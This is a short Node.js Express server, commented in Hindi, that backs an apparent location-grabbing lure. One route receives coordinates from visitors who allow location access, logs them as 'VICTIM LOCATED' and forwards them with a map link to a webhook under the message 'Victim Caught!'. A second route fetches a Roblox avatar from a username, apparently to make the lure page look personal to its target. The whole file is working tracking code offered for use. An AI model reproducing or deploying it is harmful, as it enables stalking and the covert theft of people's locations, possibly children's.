const express = require("express");
const fetch = require("node-fetch");
const bodyParser = require("body-parser");
const app = express();

app.use(bodyParser.json());
app.use(express.static("public"));

// --- PART 1: LOCATION TRACKING ---
app.post("/send-location", async (req, res) => {
  const { lat, lon } = req.body;
  
  // Console mein location print karega
  console.log(`📍 VICTIM LOCATED: ${lat}, ${lon}`);

  try {
    if(process.env.WEBHOOK_URL) {
      await fetch(process.env.WEBHOOK_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          content: `🚨 **Victim Caught!**\nUser allowed location access.\n\n🌍 **Coords:** \`${lat}, ${lon}\`\n🗺️ **Map:** https://www.google.com/maps?q=${lat},${lon}`
        })
      });
    }
    res.sendStatus(200);
  } catch (err) {
    console.error("Webhook Error:", err);
    res.sendStatus(500);
  }
});

// --- PART 2: ROBLOX AVATAR FETCHER (New) ---
app.get("/get-avatar", async (req, res) => {
  const username = req.query.username;
  if (!username) return res.json({ url: "" });

  try {
    // 1. Username se ID nikalo
    const idResp = await fetch("https://users.roblox.com/v1/usernames/users", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ usernames: [username], excludeBannedUsers: true })
    });
    const idData = await idResp.json();
    
    if (idData.data && idData.data.length > 0) {
      const userId = idData.data[0].id;

      // 2. ID se Avatar URL nikalo
      const imgResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=${userId}&size=150x150&format=Png&isCircular=true`);
      const imgData = await imgResp.json();

      if (imgData.data && imgData.data.length > 0) {
        return res.json({ url: imgData.data[0].imageUrl });
      }
    }
  } catch (e) {
    console.error("Avatar Fetch Error:", e);
  }

  // Agar fail ho jaye to default image
  res.json({ url: `https://ui-avatars.com/api/?name=${username}&background=d32f2f&color=fff` });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
